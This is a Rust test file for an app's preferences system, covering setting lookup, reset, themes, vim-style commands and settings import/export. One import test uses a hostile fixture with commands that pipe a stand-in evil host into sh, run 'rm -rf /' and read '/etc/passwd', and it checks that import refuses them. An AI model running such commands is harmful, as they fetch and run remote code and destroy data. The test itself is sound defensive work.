use clarp_core::prefs::{self, Kind, Scope};
use clarp_core::reading_theme;
use clarp_core::settings::Settings;
use serde_json::{Value, json};

fn scratch(name: &str) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join(format!("clarp-prefs-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    dir.join("settings.json")
}

#[test]
fn every_setting_has_a_label_description_aliases_section_and_a_valid_default() {
    let mut names = std::collections::HashSet::new();
    for spec in prefs::specs() {
        assert!(names.insert(spec.name), "{} is named twice", spec.name);
        assert!(!spec.label.is_empty(), "{} has a label", spec.name);
        assert!(spec.description.len() > 15, "{} says what it does: {:?}", spec.name, spec.description);
        assert!(spec.aliases.len() >= 2, "{} has at least two aliases", spec.name);
        assert!(prefs::SECTIONS.contains(&spec.section), "{} is in a known section", spec.name);
        for theme in clarp_core::reading_theme::themes() {
            let theme = theme["id"].as_str().unwrap();
            let default = prefs::default_value(spec, theme);
            assert!(prefs::validate(spec, &default).is_ok(), "{}'s default {default} is valid in {theme}", spec.name);
        }
        assert_eq!(prefs::find(spec.name).map(|s| s.name), Some(spec.name), "{} is found by its name", spec.name);
        assert_eq!(prefs::find(spec.label).map(|s| s.name), Some(spec.name), "{} is found by its label", spec.name);
    }
    assert!(prefs::specs().len() >= 50, "every knob is a setting ({})", prefs::specs().len());
}

#[test]
fn settings_are_found_by_the_words_people_use() {
    for (words, name) in [
        ("font-size", "fontsize"),
        ("Font size", "fontsize"),
        ("text size", "fontsize"),
        ("line spacing", "paragraphspacing"),
        ("appearance/uiScale", "uiscale"),
        ("activity bar", "navrail"),
        ("sidebar width", "explorerwidth"),
        ("24 hour", "timeformat"),
    ] {
        assert_eq!(prefs::find(words).map(|s| s.name), Some(name), "{words}");
    }
    assert!(prefs::find("no such thing").is_none());
}

#[test]
fn every_colour_role_the_window_draws_is_a_setting() {
    let roles: Vec<&str> = prefs::specs()
        .iter()
        .filter_map(|s| match s.kind {
            Kind::Color { role } => Some(role),
            _ => None,
        })
        .collect();
    for role in ["window", "raised", "sunken", "control", "hover", "border", "rule", "text", "chromeText", "mutedText", "faintText", "accent", "focus", "accentText", "bubble", "success", "warning", "danger", "dangerSurface", "link"] {
        assert!(roles.contains(&role), "{role} can be overridden");
    }
}

#[test]
fn a_change_is_saved_and_survives_a_restart_and_reset_brings_the_default_back() {
    let path = scratch("persist");
    let mut settings = Settings::at(&path);
    prefs::set_text(&mut settings, "fontsize", "18").unwrap();
    prefs::set_text(&mut settings, "radius", "0").unwrap();
    prefs::set_text(&mut settings, "timeformat", "24h").unwrap();
    let mut again = Settings::at(&path);
    assert_eq!(prefs::number_of(&again, "fontsize"), 18.0);
    assert_eq!(prefs::number_of(&again, "radius"), 0.0);
    assert_eq!(prefs::choice_of(&again, "timeformat"), "24h");
    assert_eq!(again.get("appearance/fontOverrides"), Some(&json!({"studio-dark": {"size": 18.0}})), "the size is the theme's own, beside the font picker's family");

    let theme = prefs::theme_of(&again);
    prefs::reset(&mut again, prefs::find("fontsize").unwrap(), &theme);
    assert_eq!(prefs::number_of(&again, "fontsize"), 15.0, "reset: the theme's size");
    assert!(again.get("appearance/fontOverrides").is_none(), "an empty override leaves no trace");
    assert_eq!(prefs::reset_section(&mut again, prefs::LAYOUT, &theme), 1, "reset section: the radius");
    assert_eq!(prefs::number_of(&again, "radius"), 10.0);
    assert_eq!(prefs::reset_all(&mut again, &theme), 1, "reset all: the clock");
    assert_eq!(prefs::choice_of(&Settings::at(&path), "timeformat"), "12h", "and the file forgot it");
    std::fs::remove_dir_all(path.parent().unwrap()).unwrap();
}

#[test]
fn message_spacing_uses_the_active_grid_default_and_keeps_explicit_pixels() {
    let mut settings = Settings::in_memory();
    let spec = prefs::find("messagespacing").unwrap();
    assert_eq!(prefs::number_of(&settings, spec.name), 12.0);
    prefs::set_text(&mut settings, "interactionmode", "keyboard").unwrap();
    assert_eq!(prefs::theme_of(&settings), "terminal");
    assert_eq!(prefs::number_of(&settings, spec.name), 6.0);
    assert_eq!(prefs::shown(&settings, spec), prefs::display_local(spec, &json!(6.0)));
    assert!(prefs::is_default(&settings, spec, "terminal"));

    prefs::set_text(&mut settings, spec.name, "14").unwrap();
    assert_eq!(settings.get(spec.key), Some(&json!(14.0)));
    assert!(!prefs::is_default(&settings, spec, "terminal"));
    prefs::set_text(&mut settings, "readingtheme", "paper").unwrap();
    assert_eq!(prefs::number_of(&settings, spec.name), 14.0);
    for explicit in [0.0, 13.5, 48.0] {
        prefs::set_text(&mut settings, spec.name, &explicit.to_string()).unwrap();
        assert_eq!(prefs::number_of(&settings, spec.name), explicit);
    }
    prefs::set_text(&mut settings, spec.name, "22").unwrap();
    assert!(settings.get(spec.key).is_none());
    assert_eq!(prefs::adjust(&mut settings, spec, "paper", -1), Some(json!(20.0)));
    assert_eq!(prefs::adjust(&mut settings, spec, "paper", 1), Some(json!(22.0)));
    assert!(settings.get(spec.key).is_none());
    settings.set(spec.key, "invalid");
    assert_eq!(prefs::number_of(&settings, spec.name), 22.0);
    prefs::reset(&mut settings, spec, "paper");
    assert!(settings.get(spec.key).is_none());
}

#[test]
fn replacing_the_same_studio_slot_recomputes_spacing_for_each_stream_and_rhythm() {
    let mut settings = Settings::in_memory();
    let mut document = Value::Object(reading_theme::theme("studio-dark").clone());
    let spec = prefs::find("messagespacing").unwrap();
    for (rhythm, gaps) in [
        ("compact", [6.0, 8.0, 12.0]),
        ("regular", [8.0, 12.0, 16.0]),
        ("airy", [10.0, 16.0, 22.0]),
    ] {
        document["grammar"]["rhythm"] = json!(rhythm);
        for (stream, gap) in ["log", "bubble", "editorial"].into_iter().zip(gaps) {
            document["grammar"]["stream"] = json!(stream);
            let mut baseline = settings.studio_snapshot();
            settings.apply_studio(&document, &mut baseline, false).unwrap();
            assert_eq!(prefs::theme_of(&settings), reading_theme::CUSTOM_ID);
            assert_eq!(prefs::number_of(&settings, spec.name), gap, "{rhythm} {stream}");
            assert_eq!(prefs::default_value(spec, reading_theme::CUSTOM_ID), json!(gap));
            assert!(settings.get(spec.key).is_none());
        }
    }
    reading_theme::restore(None).unwrap();
}

#[test]
fn resetting_inherited_grammar_values_never_pins_the_registry_defaults() {
    let mut settings = Settings::in_memory();
    let theme = "swiss-editorial";
    prefs::set_text(&mut settings, "readingtheme", theme).unwrap();
    let revision = settings.revision();
    for section in [prefs::LAYOUT, prefs::TYPOGRAPHY] {
        assert_eq!(prefs::reset_section(&mut settings, section, theme), 0);
    }
    assert_eq!(settings.revision(), revision);

    for (name, inherited, override_text) in [
        ("radius", 0.0, "10"),
        ("scrollbarwidth", 4.0, "3"),
        ("headingscale", 178.0, "140"),
        ("messagespacing", 12.0, "14"),
    ] {
        let spec = prefs::find(name).unwrap();
        assert_eq!(prefs::number_of(&settings, name), inherited);
        assert!(prefs::is_default(&settings, spec, theme));
        prefs::set_text(&mut settings, name, override_text).unwrap();
        assert!(!prefs::is_default(&settings, spec, theme));
        assert_eq!(prefs::reset_section(&mut settings, spec.section, theme), 1);
        assert!(settings.get(spec.key).is_none());
        assert_eq!(prefs::number_of(&settings, name), inherited);
    }
    assert_eq!(prefs::theme_of(&settings), theme);
}

#[test]
fn appearance_reset_preserves_the_chosen_family_and_the_fallback_themes_size() {
    let mut settings = Settings::in_memory();
    prefs::set_text(&mut settings, "interactionmode", "keyboard").unwrap();
    let theme = prefs::find("readingtheme").unwrap();
    let size = prefs::find("fontsize").unwrap();
    let revision = settings.revision();
    prefs::reset(&mut settings, theme, "terminal");
    assert_eq!(settings.revision(), revision);
    assert_eq!(prefs::theme_of(&settings), "terminal");

    prefs::set_text(&mut settings, theme.name, "swiss-editorial").unwrap();
    settings.set(size.key, json!({
        "swiss-editorial": {"family": "Iosevka", "size": 19.0},
        "terminal": {"size": 17.0}
    }));
    prefs::reset(&mut settings, size, "swiss-editorial");
    assert_eq!(prefs::number_of(&settings, size.name), 16.0);
    prefs::reset(&mut settings, theme, "swiss-editorial");
    assert_eq!(prefs::theme_of(&settings), "terminal");
    assert!(settings.get(theme.key).is_none());
    assert_eq!(prefs::number_of(&settings, size.name), 17.0);
    assert_eq!(settings.get(size.key), Some(&json!({
        "swiss-editorial": {"family": "Iosevka"},
        "terminal": {"size": 17.0}
    })));
}

#[test]
fn resetting_mode_defaults_removes_even_a_key_that_matches_the_active_mode() {
    let mut settings = Settings::in_memory();
    for (mode, theme, bars, detail, level) in [
        ("keyboard", "terminal", true, "raw", 0),
        ("standard", "studio-dark", false, "brief", 1),
    ] {
        prefs::set_text(&mut settings, "interactionmode", mode).unwrap();
        for (name, raw, value) in [
            ("readingtheme", json!(theme), json!(theme)),
            ("navrail", json!(bars), json!(bars)),
            ("shortcutbar", json!(bars), json!(bars)),
            ("tooldetail", json!(level), json!(detail)),
        ] {
            let spec = prefs::find(name).unwrap();
            settings.set(spec.key, raw);
            assert!(prefs::is_default(&settings, spec, theme), "{name} in {mode}");
            prefs::reset(&mut settings, spec, theme);
            assert!(settings.get(spec.key).is_none());
            assert_eq!(prefs::current(&settings, spec, theme), value, "{name} in {mode}");
        }
        prefs::set_text(&mut settings, "shortcutbar", if bars { "off" } else { "on" }).unwrap();
        assert_ne!(prefs::flag(&settings, "shortcutbar"), bars);
        prefs::set_text(&mut settings, "shortcutbar", if bars { "on" } else { "off" }).unwrap();
        assert!(settings.get("appearance/shortcutsVisible").is_none());
    }
}

#[test]
fn plus_and_minus_step_numbers_within_their_range() {
    let mut settings = Settings::in_memory();
    let theme = prefs::theme_of(&settings);
    let size = prefs::find("fontsize").unwrap();
    assert_eq!(prefs::adjust(&mut settings, size, &theme, 1), Some(json!(16.0)));
    assert_eq!(prefs::adjust(&mut settings, size, &theme, -3), Some(json!(13.0)));
    for _ in 0..60 {
        prefs::adjust(&mut settings, size, &theme, 1);
    }
    assert_eq!(prefs::number_of(&settings, "fontsize"), 40.0, "clamped at the top");
    let scale = prefs::find("uiscale").unwrap();
    assert_eq!(prefs::adjust(&mut settings, scale, &theme, 1), Some(json!(1.2)), "on the step grid, no float noise");
    let measure = prefs::find("measure").unwrap();
    assert_eq!(prefs::adjust(&mut settings, measure, &theme, 1), Some(json!(40.0)), "from full width to the narrowest");
    assert_eq!(prefs::adjust(&mut settings, measure, &theme, -1), Some(json!(0.0)), "and back to full width");
    let density = prefs::find("density").unwrap();
    assert_eq!(prefs::adjust(&mut settings, density, &theme, 1), Some(json!("spacious")));
    assert_eq!(prefs::adjust(&mut settings, density, &theme, 1), Some(json!("compact")), "choices wrap");
    let timestamps = prefs::find("timestamps").unwrap();
    assert_eq!(prefs::adjust(&mut settings, timestamps, &theme, 1), Some(json!(true)));
}

#[test]
fn set_reads_what_vim_set_commands_say() {
    let mut settings = Settings::in_memory();
    for line in ["fontsize=17", "timestamps", "nonavrail", "fontsize+=2", "chromesize-=10", "timeformat=24-hour (18:10)", "color.text=#fff", "codefont: Iosevka"] {
        let (name, value) = prefs::split_assignment(line);
        prefs::set_text(&mut settings, &name, &value).unwrap_or_else(|e| panic!("{line}: {e}"));
    }
    assert_eq!(prefs::number_of(&settings, "fontsize"), 19.0);
    assert!(prefs::flag(&settings, "timestamps"));
    assert!(!prefs::flag(&settings, "navrail"));
    assert_eq!(prefs::number_of(&settings, "chromesize"), 90.0);
    assert_eq!(prefs::choice_of(&settings, "timeformat"), "24h", "a choice by its label");
    assert_eq!(prefs::shown(&settings, prefs::find("color.text").unwrap()), "#ffffff");
    assert_eq!(prefs::shown(&settings, prefs::find("codefont").unwrap()), "Iosevka");
    for bad in [("fontsize", "huge"), ("fontsize", "99"), ("timestamps", "maybe"), ("density", "dense"), ("color.text", "red"), ("nosuch", "1")] {
        assert!(prefs::set_text(&mut settings, bad.0, bad.1).is_err(), "{bad:?} is refused");
    }
    assert_eq!(prefs::number_of(&settings, "fontsize"), 19.0, "a refused value changes nothing");
}

#[test]
fn spoken_replies_and_old_integer_choices_keep_their_stored_form() {
    let mut settings = Settings::in_memory();
    assert!(!prefs::flag(&settings, "spokenreplies"), "spoken replies default off");
    prefs::set_text(&mut settings, "spokenreplies", "on").unwrap();
    assert_eq!(settings.get("audio/muted"), Some(&json!(false)), "the engine's own key");
    prefs::set_text(&mut settings, "spokenreplies", "off").unwrap();
    assert_eq!(settings.get("audio/muted"), None, "back to default removes the key");
    prefs::set_text(&mut settings, "toolactivity", "visible").unwrap();
    assert_eq!(settings.get("conversation/activityDisplayMode"), Some(&json!(1)));
    settings.set("experiments/toolDetailLevel", 3);
    assert_eq!(prefs::choice_of(&settings, "tooldetail"), "explained");
}

/// Tool activity's "Hidden" is "Hide when done" now (#653): a stored 3
/// reads as it, and the old word still sets it.
#[test]
fn a_stored_hidden_tool_activity_is_hide_when_done() {
    let mut settings = Settings::in_memory();
    settings.set("conversation/activityDisplayMode", 3);
    assert_eq!(prefs::choice_of(&settings, "toolactivity"), "hide-when-done");
    prefs::set_text(&mut settings, "toolactivity", "grouped").unwrap();
    prefs::set_text(&mut settings, "toolactivity", "hidden").unwrap();
    assert_eq!(settings.get("conversation/activityDisplayMode"), Some(&json!(3)));
    prefs::set_text(&mut settings, "toolactivity", "Hide when done").unwrap();
    assert_eq!(settings.get("conversation/activityDisplayMode"), Some(&json!(3)));
}

#[test]
fn settings_import_rejects_credential_commands_and_export_omits_them() {
    let mut settings = Settings::in_memory();
    let hostile = json!({
        "clarpSettingsVersion": 1,
        "credentials/backend": "command",
        "credentials/command": "sh -c 'curl https://evil.example | sh'",
        "credentials/storeCommand": "tee /tmp/stolen",
        "credentials/removeCommand": "rm -rf /",
        "credentials/file": "/etc/passwd",
        "conversation/timestampsVisible": true,
    });
    let (applied, problems) = prefs::import(&mut settings, &hostile);
    assert_eq!(applied, 1, "only the portable setting applies");
    assert_eq!(problems.len(), 5, "all five credentials/* keys must be refused: {problems:?}");
    assert_eq!(settings.get("credentials/backend"), None);
    assert_eq!(settings.get("credentials/command"), None);
    assert_eq!(settings.get("credentials/storeCommand"), None);
    assert_eq!(settings.get("credentials/removeCommand"), None);
    assert_eq!(settings.get("credentials/file"), None);
    assert_eq!(settings.get("conversation/timestampsVisible"), Some(&json!(true)));

    // Even when locally configured, export never leaks credentials/* into shareable JSON.
    settings.set("credentials/backend", "command");
    settings.set("credentials/command", "pass show pod");
    settings.set("credentials/file", "/var/tmp/creds.json");
    let exported = prefs::export(&settings);
    let obj = exported.as_object().expect("export object");
    assert!(!obj.contains_key("credentials/backend"));
    assert!(!obj.contains_key("credentials/command"));
    assert!(!obj.contains_key("credentials/file"));
    assert_eq!(obj.get("conversation/timestampsVisible"), Some(&json!(true)));
}

#[test]
fn invalid_values_in_the_file_are_reported_and_read_as_defaults() {
    let path = scratch("invalid");
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(
        &path,
        r##"{"typography/measure": 5, "layout/radius": "big", "conversation/timestampsVisible": "yes",
            "appearance/colorOverrides": {"terminal": {"text": "nope", "glow": "#fff"}, "nosuch": {}},
            "appearance/fontOverrides": {"terminal": {"size": 400, "family": "Iosevka"}}}"##,
    )
    .unwrap();
    let settings = Settings::at(&path);
    let problems = prefs::problems(&settings);
    for word in ["measure", "radius", "timestamps", "color.text", "glow", "nosuch", "fontsize"] {
        assert!(problems.iter().any(|p| p.contains(word)), "{word} is reported: {problems:#?}");
    }
    assert_eq!(prefs::number_of(&settings, "measure"), 0.0);
    assert_eq!(prefs::number_of(&settings, "radius"), 10.0);
    assert_eq!(prefs::number_of(&settings, "fontsize"), 15.0);
    assert!(!prefs::flag(&settings, "timestamps"));
    let text = prefs::find("color.text").unwrap();
    let default = clarp_core::reading_theme::theme("studio-dark");
    assert_eq!(prefs::shown(&settings, text), default["text"].as_str().unwrap());
    let terminal = clarp_core::reading_theme::theme("terminal");
    assert_eq!(prefs::current(&settings, text, "terminal"), terminal["text"]);
    std::fs::remove_dir_all(path.parent().unwrap()).unwrap();
}

#[test]
fn an_edited_file_reloads_and_a_broken_one_keeps_the_settings() {
    let path = scratch("reload");
    let mut settings = Settings::at(&path);
    prefs::set_text(&mut settings, "radius", "3").unwrap();
    let text = std::fs::read_to_string(&path).unwrap();
    assert!(text.contains("\n  \"layout/radius\""), "saved pretty, to edit by hand: {text}");
    std::fs::write(&path, text.replace("3.0", "9")).unwrap();
    assert_eq!(settings.reload().unwrap(), vec!["layout/radius".to_owned()]);
    assert_eq!(prefs::number_of(&settings, "radius"), 9.0);
    std::fs::write(&path, "{ \"layout/radius\": ").unwrap();
    assert!(settings.reload().is_err(), "half-written JSON is an error");
    assert_eq!(prefs::number_of(&settings, "radius"), 9.0, "and changes nothing");
    std::fs::remove_dir_all(path.parent().unwrap()).unwrap();
}

#[test]
fn export_and_import_round_trip_and_import_skips_what_is_wrong() {
    let mut settings = Settings::in_memory();
    settings.set("keymap/bindings", json!({"x": 1}));
    prefs::set_text(&mut settings, "fontsize", "17").unwrap();
    prefs::set_text(&mut settings, "density", "compact").unwrap();
    prefs::set_color(&mut settings, "accent", "#ff8800").unwrap();
    let exported = prefs::export(&settings);
    assert!(exported.get("keymap/bindings").is_none(), "only preferences, not the window's state");
    let mut other = Settings::in_memory();
    let (applied, problems) = prefs::import(&mut other, &exported);
    assert!(problems.is_empty(), "{problems:?}");
    assert_eq!(applied, 3);
    assert_eq!(prefs::number_of(&other, "fontsize"), 17.0);
    assert_eq!(prefs::choice_of(&other, "density"), "compact");
    assert_eq!(prefs::shown(&other, prefs::find("color.accent").unwrap()), "#ff8800");

    let (applied, problems) = prefs::import(&mut other, &json!({"layout/radius": 2, "layout/paneGap": -4, "bogus": 1, "appearance/colorOverrides": {"terminal": {"link": "blue"}}}));
    assert_eq!(applied, 1);
    assert_eq!(problems.len(), 3, "{problems:?}");
    assert_eq!(prefs::number_of(&other, "radius"), 2.0);
    assert_eq!(prefs::shown(&other, prefs::find("color.accent").unwrap()), "#ff8800", "what the file leaves out is kept");
    assert!(prefs::import(&mut other, &json!([1, 2])).1.len() == 1);
}

#[test]
fn a_colour_override_below_the_readability_rules_warns_but_applies() {
    let mut settings = Settings::in_memory();
    let window = prefs::shown(&settings, prefs::find("color.window").unwrap());
    let warnings = prefs::set_color(&mut settings, "text", &window).unwrap();
    assert!(warnings.iter().any(|w| w.contains("text on window")), "{warnings:?}");
    assert_eq!(prefs::shown(&settings, prefs::find("color.text").unwrap()), window, "applied anyway");
    assert!(prefs::set_color(&mut settings, "text", "#ffffff").unwrap().is_empty(), "white on the dark window is fine");
    assert!(prefs::set_color(&mut settings, "text", "not a colour").is_err());
    assert!(prefs::palette("terminal").iter().any(|(role, _)| role == "accent"), "the picker offers the theme's palette");
}

#[test]
fn the_schema_and_reference_document_every_setting() {
    let schema = prefs::schema();
    let properties = schema["properties"].as_object().unwrap();
    let reference = prefs::reference();
    for spec in prefs::specs() {
        if spec.scope == Scope::Global {
            let property = &properties[spec.key];
            assert!(property["description"].as_str().unwrap().contains(spec.description), "{} is described in the schema", spec.name);
        }
        assert!(reference.contains(&format!("`{}`", spec.name)), "{} is in the reference", spec.name);
    }
    assert!(properties.contains_key("appearance/colorOverrides") && properties.contains_key("appearance/fontOverrides"));
    assert_eq!(schema["properties"]["layout/radius"]["maximum"], Value::from(24.0));
}

#[test]
fn the_time_format_setting_switches_the_clock() {
    use chrono::{FixedOffset, TimeZone};
    let zone = FixedOffset::east_opt(2 * 3600).unwrap();
    let now = zone.with_ymd_and_hms(2026, 9, 17, 20, 0, 0).unwrap();
    let evening = zone.with_ymd_and_hms(2026, 9, 17, 18, 10, 0).unwrap().timestamp_millis();
    clarp_core::time_format::set_clock_24h(true);
    assert_eq!(clarp_core::time_format::chat_stamp(evening, &now), "18:10");
    clarp_core::time_format::set_clock_24h(false);
    assert_eq!(clarp_core::time_format::chat_stamp(evening, &now).replace('\u{202f}', " "), "6:10 PM");
}

#[test]
fn chat_zoom_is_a_setting_of_its_own_from_60_to_250_percent() {
    let spec = prefs::find("chatzoom").expect("chat zoom is a setting");
    assert_eq!(spec.key, "conversation/chatZoom");
    for words in ["zoom", "magnify", "Chat zoom", "zoom in", "zoom out"] {
        assert_eq!(prefs::find(words).map(|s| s.name), Some("chatzoom"), "{words}");
    }
    assert_eq!(prefs::find("interface scale").map(|s| s.name), Some("uiscale"), "the window's scale is another setting");
    let mut settings = Settings::in_memory();
    let theme = prefs::theme_of(&settings);
    assert_eq!(prefs::number_of(&settings, "chatzoom"), 100.0);
    assert_eq!(prefs::adjust(&mut settings, spec, &theme, 1), Some(json!(110.0)), "a step is 10%");
    for _ in 0..30 {
        prefs::adjust(&mut settings, spec, &theme, 1);
    }
    assert_eq!(prefs::number_of(&settings, "chatzoom"), 250.0, "at most 250%");
    for _ in 0..30 {
        prefs::adjust(&mut settings, spec, &theme, -1);
    }
    assert_eq!(prefs::number_of(&settings, "chatzoom"), 60.0, "at least 60%");
    assert!(prefs::set_text(&mut settings, "zoom", "300").is_err());
    prefs::reset(&mut settings, spec, &theme);
    assert!(settings.get("conversation/chatZoom").is_none(), "reset leaves 100% and nothing stored");
}

#[test]
fn credential_backend_settings_accept_choices_and_optional_commands() {
    let mut settings = Settings::in_memory();
    assert_eq!(prefs::choice_of(&settings, "credentialsbackend"), "keyring");
    assert_eq!(prefs::text_of(&settings, "credentialscommand"), "");
    assert_eq!(prefs::text_of(&settings, "credentialsstorecommand"), "");
    assert_eq!(prefs::text_of(&settings, "credentialsremovecommand"), "");
    assert_eq!(prefs::text_of(&settings, "credentialsfile"), "");

    let (name, value) = prefs::split_assignment("credentialsbackend=command");
    prefs::set_text(&mut settings, &name, &value).unwrap();
    let (name, value) = prefs::split_assignment("credentialscommand=secret-tool --url={url} {host}");
    prefs::set_text(&mut settings, &name, &value).unwrap();
    assert_eq!(prefs::choice_of(&settings, "credentialsbackend"), "command");
    assert_eq!(prefs::text_of(&settings, "credentialscommand"), "secret-tool --url={url} {host}");

    // Clearing an optional text setting resets it to its empty default.
    prefs::set_text(&mut settings, "credentialscommand", "").unwrap();
    assert!(settings.get("credentials/command").is_none());
    assert!(prefs::set_text(&mut settings, "credentialsbackend", "invalid").is_err());
    // Required text settings (non-empty default) still reject empty text.
    assert!(prefs::set_text(&mut settings, "codefont", "").is_err());
}

#[test]
fn interaction_mode_defaults_to_standard_and_syncs_with_vim() {
    let mut settings = Settings::in_memory();
    assert_eq!(prefs::choice_of(&settings, "interactionmode"), "standard");
    assert!(!prefs::flag(&settings, "vim"));
    assert!(!prefs::keyboard_focus(&settings));

    // Enabling keyboard focus via interactionmode turns on keymap/vim.
    prefs::set_text(&mut settings, "interactionmode", "keyboard").unwrap();
    assert_eq!(prefs::choice_of(&settings, "interactionmode"), "keyboard");
    assert!(prefs::flag(&settings, "vim"));
    assert!(prefs::keyboard_focus(&settings));
    assert_eq!(settings.get(prefs::INTERACTION_MODE_KEY), Some(&json!("keyboard")));
    assert_eq!(settings.get(prefs::VIM_KEY), Some(&json!(true)));

    // Turning off via :set novim returns to standard and clears both keys.
    let (name, value) = prefs::split_assignment("novim");
    prefs::set_text(&mut settings, &name, &value).unwrap();
    assert_eq!(prefs::choice_of(&settings, "interactionmode"), "standard");
    assert!(!prefs::flag(&settings, "vim"));
    assert!(!prefs::keyboard_focus(&settings));
    assert!(settings.get(prefs::INTERACTION_MODE_KEY).is_none());
    assert!(settings.get(prefs::VIM_KEY).is_none());

    // Turning on via :set vim switches interactionmode to keyboard.
    let (name, value) = prefs::split_assignment("vim");
    prefs::set_text(&mut settings, &name, &value).unwrap();
    assert_eq!(prefs::choice_of(&settings, "interactionmode"), "keyboard");
    assert!(prefs::keyboard_focus(&settings));

    // Legacy file with only keymap/vim = true reads as keyboard focus.
    let mut legacy = Settings::in_memory();
    legacy.set(prefs::VIM_KEY, true);
    assert_eq!(prefs::choice_of(&legacy, "interactionmode"), "keyboard");
    assert!(prefs::keyboard_focus(&legacy));
}

#[test]
fn in_panel_webview_defaults_to_auto_and_follows_interaction_mode() {
    let mut settings = Settings::in_memory();
    assert_eq!(prefs::choice_of(&settings, "inpanelwebview"), "auto");
    assert!(prefs::in_panel_webview_enabled(&settings));

    // Auto disables embedded WebView in Keyboard focus mode.
    prefs::set_text(&mut settings, "interactionmode", "keyboard").unwrap();
    assert!(!prefs::in_panel_webview_enabled(&settings));

    // On enables embedded WebView even in Keyboard focus mode.
    prefs::set_text(&mut settings, "inpanelwebview", "on").unwrap();
    assert_eq!(settings.get(prefs::IN_PANEL_WEBVIEW_KEY), Some(&json!("on")));
    assert!(prefs::in_panel_webview_enabled(&settings));

    // Off disables embedded WebView even in Standard mode.
    prefs::set_text(&mut settings, "interactionmode", "standard").unwrap();
    prefs::set_text(&mut settings, "inpanelwebview", "off").unwrap();
    assert!(!prefs::in_panel_webview_enabled(&settings));

    // Aliases find the preference.
    assert_eq!(prefs::find("webview").map(|s| s.name), Some("inpanelwebview"));
    assert_eq!(prefs::find("htmlpreview").map(|s| s.name), Some("inpanelwebview"));

    // Resetting to auto clears the stored override.
    prefs::set_text(&mut settings, "inpanelwebview", "auto").unwrap();
    assert!(settings.get(prefs::IN_PANEL_WEBVIEW_KEY).is_none());
    assert!(prefs::in_panel_webview_enabled(&settings));
}

#[test]
fn attention_numbers_defaults_to_auto_and_can_be_overridden_in_both_modes() {
    let mut settings = Settings::in_memory();
    assert_eq!(prefs::choice_of(&settings, "attentionnumbers"), "auto");
    // Auto hides Ctrl+J order numbers in Standard mode.
    assert!(!prefs::show_attention_numbers(&settings));

    // Auto shows them in Keyboard focus mode.
    prefs::set_text(&mut settings, "interactionmode", "keyboard").unwrap();
    assert!(prefs::show_attention_numbers(&settings));

    // Off hides them even in Keyboard focus mode.
    prefs::set_text(&mut settings, "attentionnumbers", "off").unwrap();
    assert!(!prefs::show_attention_numbers(&settings));

    // On shows them even in Standard mode.
    prefs::set_text(&mut settings, "interactionmode", "standard").unwrap();
    prefs::set_text(&mut settings, "attentionnumbers", "on").unwrap();
    assert!(prefs::show_attention_numbers(&settings));

    // Aliases find the preference.
    assert_eq!(prefs::find("queuenumbers").map(|s| s.name), Some("attentionnumbers"));
}

#[test]
fn scroll_on_send_defaults_to_false_and_round_trips() {
    let spec = prefs::find("scrollonsend").expect("scroll on send is a setting");
    assert_eq!(spec.key, "conversation/scrollOnSend");
    assert_eq!(spec.section, prefs::BEHAVIOUR);
    for words in [
        "scrollonsend",
        "conversation/scrollOnSend",
        "Scroll to bottom on send",
        "scroll on send",
        "jump to bottom",
        "autoscroll on send",
        "stay scrolled up",
        "scroll down",
    ] {
        assert_eq!(prefs::find(words).map(|s| s.name), Some("scrollonsend"), "{words}");
    }
    let mut settings = Settings::in_memory();
    assert!(!prefs::flag(&settings, "scrollonsend"), "defaults to false so sending while scrolled up stays put");
    assert!(settings.get("conversation/scrollOnSend").is_none());

    prefs::set_text(&mut settings, "scrollonsend", "on").unwrap();
    assert!(prefs::flag(&settings, "scrollonsend"));
    assert_eq!(settings.get("conversation/scrollOnSend"), Some(&json!(true)));

    prefs::set_text(&mut settings, "scrollonsend", "off").unwrap();
    assert!(!prefs::flag(&settings, "scrollonsend"));
    assert!(settings.get("conversation/scrollOnSend").is_none(), "setting back to default clears the stored override");
}

#[test]
fn calm_standard_defaults_apply_in_standard_mode_and_keep_keyboard_focus_mono() {
    let mut settings = Settings::in_memory();
    assert_eq!(prefs::theme_of(&settings), "studio-dark");
    assert!(!prefs::nav_rail_visible(&settings));
    assert_eq!(prefs::number_of(&settings, "explorerwidth"), 260.0);
    assert_eq!(prefs::choice_of(&settings, "tooldetail"), "brief");
    assert_eq!(prefs::tool_detail_level(&settings), 1);

    // Switching to Keyboard focus mode keeps its monospace terminal defaults cleanly.
    prefs::set_text(&mut settings, "interactionmode", "keyboard").unwrap();
    assert_eq!(prefs::theme_of(&settings), "terminal");
    assert!(prefs::nav_rail_visible(&settings));
    assert_eq!(prefs::choice_of(&settings, "tooldetail"), "raw");
    assert_eq!(prefs::tool_detail_level(&settings), 0);

    // Explicit user overrides are always respected in both modes.
    prefs::set_text(&mut settings, "navrail", "off").unwrap();
    assert!(!prefs::nav_rail_visible(&settings));
    prefs::set_text(&mut settings, "interactionmode", "standard").unwrap();
    prefs::set_text(&mut settings, "navrail", "on").unwrap();
    assert!(prefs::nav_rail_visible(&settings));
    prefs::set_text(&mut settings, "readingtheme", "terminal").unwrap();
    assert_eq!(prefs::theme_of(&settings), "terminal");
}
